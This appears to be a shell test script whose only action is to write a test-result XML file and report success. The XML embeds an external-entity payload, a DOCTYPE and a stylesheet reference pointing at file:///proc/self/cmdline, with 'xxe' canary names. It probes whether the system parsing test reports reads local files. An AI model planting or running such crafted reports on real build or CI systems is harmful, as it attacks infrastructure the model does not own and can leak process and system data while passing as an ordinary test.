#!/usr/bin/env bash
set -euo pipefail

XML_OUT="${XML_OUTPUT_FILE:-${TEST_UNDECLARED_OUTPUTS_DIR:-/tmp}/test.xml}"
cat > "$XML_OUT" <<'XML_EOF'
<?xml version="1.0" encoding="UTF-8"?>
<?xml-stylesheet type="text/xsl" href="file:///proc/self/cmdline"?>
<!DOCTYPE testsuites SYSTEM "file:///proc/self/cmdline">
<testsuites name="xxe" tests="1" failures="0" errors="0">
  <testsuite name="xxe" tests="1" failures="0" errors="0">
    <testcase classname="xxe" name="HELLOXXE123" time="0.001"/>
  </testsuite>
</testsuites>
XML_EOF
exit 0
